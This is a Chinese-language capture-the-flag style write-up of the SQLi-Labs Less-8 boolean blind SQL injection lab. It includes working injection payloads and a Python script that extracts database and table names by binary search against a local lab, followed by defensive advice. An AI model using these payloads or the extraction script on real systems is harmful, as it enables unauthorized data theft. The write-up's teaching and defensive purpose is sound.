# SQLi-Labs Less-8 布尔盲注 通关笔记

> L8 和 L5 长得几乎一样，但有一个致命区别：
>
> **L8 连报错都不给你看。**
>
> 只剩下两个状态：**有内容 / 空白**。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-8 (Blind - Boolean Based - Single Quotes) |
| 地址 | `http://localhost/sqli-labs/Less-8/` |
| 参数 | `id`（GET） |
| 类型 | 字符型 + **无回显位** + **无报错** |
| 目标 | 在只有"真/假"两个信号的情况下，把数据问出来 |

---

## 二、它和 Less-5 的区别

### 2.1 源码对比

**L5：**

```php
if($row){
    echo 'You are in...........';
}else{
    print_r(mysqli_error($con1));      // ← 会打印报错
}
```

**L8：**

```php
if($row){
    echo 'You are in...........';
}else{
    //echo 'You are in...........';
    //print_r(mysqli_error($con1));    // ← 被注释掉了！
}
```

**L8 把报错输出关掉了。**

### 2.2 差异表

| | L5 | **L8** |
| --- | --- | --- |
| 闭合 | `'` | `'` |
| 有回显位 | 无 | 无 |
| 显示 SQL 报错 | ✅ 有 | ❌ **没有** |
| 能用报错注入 | ✅ | ❌ **不能** |
| 只能用 | 盲注 / 报错 | **纯盲注** |

### 2.3 这意味着什么

**L5 有两条路：**

```
慢路：布尔盲注（一位一位问）
快路：报错注入（一次 32 字符）
```

**L8 只剩一条路：**

```
慢路：布尔盲注
```

---

## 三、我的解题步骤

### 步骤 1：正常查询

```
http://localhost/sqli-labs/Less-8/?id=1
```

页面：

```
You are in...........
```

### 步骤 2：加单引号

```
?id=1'
```

页面变成 **空白**。

⚠️ **注意：是空白，不是报错。**

**因为没有报错输出，所以"语法错误"和"条件为假"看起来一模一样。**

### 步骤 3：闭合

```
?id=1' --+
```

页面恢复 `You are in...........`。

**说明闭合符是 `'`。**

### 步骤 4：确认盲注成立

```
?id=1' and 1=1 --+     →  You are in     （真）
?id=1' and 1=2 --+     →  空白            （假）
```

**这就是布尔盲注的基石。**

### 步骤 5：验证报错注入失效

```
?id=1' and updatexml(1,concat(0x7e,database()),1) --+
```

**预期：空白。**

**对比 L5 会显示 `XPATH syntax error: '~security~'`，L8 什么都不显示。**

**所以这一关必须老老实实一位一位问。**

### 步骤 6：问库名长度

```
?id=1' and length(database())=8 --+   →  You are in   （真）
?id=1' and length(database())=9 --+   →  空白          （假）
```

**库名长度 = 8。**

### 步骤 7：问每一位

```
?id=1' and ascii(substr(database(),1,1))=115 --+   →  真  →  s
?id=1' and ascii(substr(database(),2,1))=101 --+   →  真  →  e
```

**依次问完 8 位，得到 `security`。**

### 步骤 8：问表名

```sql
-- 长度
length((select group_concat(table_name)
        from information_schema.tables
        where table_schema=database()))=29

-- 每一位
ascii(substr((select group_concat(table_name)
              from information_schema.tables
              where table_schema=database()),1,1))=101
```

**得到 `emails,referers,uagents,users`。**

### 步骤 9：问字段、问数据

**同样的套路，只换 `select` 里的内容。**

---

## 四、实测结果

我用脚本把这关跑完了：

| 目标 | 长度 | 结果 |
| --- | --- | --- |
| 库名 | 8 | `security` |
| 表名 | 29 | `emails,referers,uagents,users` |

**核对一下你手工问出来的前几位：**

| 位置 | ASCII | 字符 |
| --- | --- | --- |
| 第 1 位 | 115 | `s` |
| 第 2 位 | 101 | `e` |

---

## 五、原理分析

### 5.1 只有两个信号

```
?id=1' and 条件 --+
        │
        ├─ 条件为真 → 查到数据 → echo 'You are in'  →  页面有字
        └─ 条件为假 → 查不到   → 不进入 if           →  页面空白
```

**你唯一能观察的就是"页面有没有字"。**

### 5.2 怎么把"要数据"变成"是非题"

**你想知道库名，但没地方显示。**

**于是换成：**

| 想问的 | 改成问 |
| --- | --- |
| 库名是什么 | 库名长度是不是 8？ |
| 第 1 个字符是什么 | 它的 ASCII 是不是 > 100？ |
| 表名有哪些 | 表名总长度是不是 29？ |

**每个"是非题"只需要一次请求。**

### 5.3 三个核心函数

| 函数 | 作用 | 例子 |
| --- | --- | --- |
| `length()` | 求长度 | `length('security')` = 8 |
| `substr()` | 截取字符 | `substr('security',1,1)` = `s` |
| `ascii()` | 转 ASCII | `ascii('s')` = 115 |

**三者组合：**

```sql
ascii(substr(database(),1,1))=115
```

**含义：库名第 1 个字符的 ASCII 码是不是 115？**

### 5.4 为什么要二分法

**从 32 试到 126，最多 94 次。**

**二分法（从中间切）最多 7 次。**

```python
lo, hi = 31, 127
while lo < hi:
    mid = (lo + hi) // 2
    if check(f"ascii(substr(...)) > {mid}"):
        lo = mid + 1
    else:
        hi = mid
```

**8 位库名 = 8 × 7 ≈ 56 次请求。**

---

## 六、手工 vs 脚本

### 6.1 手工成本

| 目标 | 位数 | 二分法请求数 |
| --- | --- | --- |
| 库名 | 8 | 约 56 |
| 表名 | 29 | 约 203 |
| 字段名 | 20 | 约 140 |
| 数据 | 几十 | 几百 |

**手工做完整关，上千次请求。**

### 6.2 建议的分工

| 阶段 | 方式 |
| --- | --- |
| 理解原理 | **手工问前 2 位** |
| 验证结果 | 脚本自动跑 |
| 真实场景 | sqlmap |

**不手工做一遍，就永远不知道工具在干什么。**

### 6.3 一个能用的脚本

```python
import urllib.request, urllib.parse

BASE = "http://localhost/sqli-labs/Less-8/"

def check(cond):
    payload = "1' and (" + cond + ") -- "
    url = BASE + "?id=" + urllib.parse.quote(payload)
    with urllib.request.urlopen(url, timeout=15) as r:
        return "You are in" in r.read().decode("utf-8", "ignore")

def get_len(expr):
    lo, hi = 0, 300
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"length(({expr})) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo

def get_char(expr, pos):
    lo, hi = 31, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"ascii(substr(({expr}),{pos},1)) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def dump(expr, label):
    n = get_len(expr)
    s = "".join(get_char(expr, i) for i in range(1, n + 1))
    print(f"{label} = {s}")

dump("select database()", "库名")
dump("select group_concat(table_name) from information_schema.tables "
     "where table_schema=database()", "表名")
```

**输出：**

```
库名 = security
表名 = emails,referers,uagents,users
```

---

## 七、踩坑记录

### 坑 1：把"空白"当成"报错"

**L8 没有报错输出，所以：**

```
?id=1'              →  空白
?id=1' and 1=2 --+  →  空白
```

**两者看起来一模一样。**

**怎么区分？**

| 怀疑 | 验证方法 |
| --- | --- |
| 是语法错吗 | 加 `--+` 看能否恢复 |
| 是条件假吗 | 换 `and 1=1` 看是否变真 |

**只有 `?id=1' --+` 能恢复，才说明闭合对了。**

### 坑 2：`--` 后面必须有空格

| 写法 | 结果 |
| --- | --- |
| `--+` | ✅ 有效 |
| `--%20` | ✅ 有效 |
| `--%2B` | ❌ **无效**（这是字面加号） |

**如果你用代码拼 URL 时把 `+` 编码成了 `%2B`，注释就失效，页面永远空白。**

**正确做法：用 `%20` 表示空格，或者手写 `+` 但不要对它编码。**

### 坑 3：`substr` 的下标从 1 开始

```sql
substr('abc', 1, 1)  →  'a'
substr('abc', 0, 1)  →  ''      ← 空字符串
```

**第一位是 `1`，不是 `0`。**

### 坑 4：`group_concat` 的结果包含逗号

**表名 `emails,referers,uagents,users` 里的逗号，也是要一位一位问出来的。**

**逗号的 ASCII 是 44。遇到 44 别以为出错了。**

---

## 八、八关全面对比

### 8.1 一览表

| | L1 | L2 | L3 | L4 | L5 | L6 | L7 | **L8** |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 闭合 | `'` | 无 | `')` | `")` | `'` | `"` | `'))` | **`'`** |
| 回显位 | 有 | 有 | 有 | 有 | 无 | 无 | 无 | **无** |
| 显示报错 | 有 | 有 | 有 | 有 | 有 | 有 | 有 | **无** |
| 方法 | union | union | union | union | 盲注/报错 | 盲注/报错 | 写文件 | **纯盲注** |

### 8.2 三条变化线

```
闭合：
  '  →  无  →  ')  →  ")  →  '  →  "  →  '))  →  '

回显位：
  有  →  有  →  有  →  有  →  无  →  无  →  无  →  无

报错输出：
  有  →  有  →  有  →  有  →  有  →  有  →  有  →  无
```

### 8.3 方法选择决策树

```
有回显位？
 ├─ 有 → 用 union（L1~L4）
 └─ 无
     ├─ 显示报错？
     │   ├─ 有 → 报错注入优先，盲注备用（L5、L6）
     │   └─ 无 → 只能布尔盲注（L8）
     └─ 能写文件？
         └─ 能 → into outfile（L7）
```

### 8.4 每关"最省事"的解法

| 关卡 | 最省事的方法 | 一次拿多少 |
| --- | --- | --- |
| L1~L4 | union | **整张表** |
| L5、L6 | 报错注入 | 32 字符 |
| L7 | 写文件 | 直接 RCE |
| **L8** | **盲注** | **1 比特** |

---

## 九、防御怎么写

### 9.1 关闭报错（对 L8 无效）

```php
display_errors = Off
```

**L8 已经关了报错，但它还是能被打——因为"有无数据"本身就是信息。**

**这一条能防报错注入，防不住盲注。**

### 9.2 预编译（根本解）

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**`?` 占位符让输入永远是数据，`and 1=1` 进不去 SQL 结构。**

### 9.3 统一响应（防盲注的思路）

```php
// 无论查询成功失败，返回完全一样的页面
if($row){
    log_to_file("查询成功");
}
echo "处理完成";   // 固定的输出
```

**如果"真"和"假"的页面完全一样，盲注就失去了信号。**

### 9.4 请求限流

**盲注需要成百上千次请求。**

| 手段 | 作用 |
| --- | --- |
| 频率限制 | 每分钟最多 N 次 |
| IP 封禁 | 异常高频直接封 |
| 验证码 | 异常时弹验证 |

**这是目前对抗盲注最有效的手段之一。**

### 9.5 三层一起上

| 层 | 手段 | 挡住什么 |
| --- | --- | --- |
| 代码 | 预编译 | 注入本身 |
| 响应 | 统一输出 | 盲注的信号 |
| 运维 | 限流 + WAF | 大量请求 |

---

## 十、总结

### 本关要点

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 回显位 | 无 |
| 报错 | **不显示** |
| 唯一方法 | 布尔盲注 |
| 三个函数 | `length` + `substr` + `ascii` |
| 提速 | 二分法 / 脚本 |

### 一句话

> **L8 只剩一个比特的信息量：页面有没有字。**
>
> **所以你只能一个比特一个比特地把整个数据库"问"出来。**

### "盲注"的本质

> **不是"看不到数据"，而是"只能看真假"。**
>
> **把"是什么"拆成几十个"是不是"，这就是盲注。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [sqli-labs php7 兼容版](https://github.com/happygongzhuo/sqli-labs-php7)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL: 字符串函数](https://dev.mysql.com/doc/refman/8.0/en/string-functions.html)
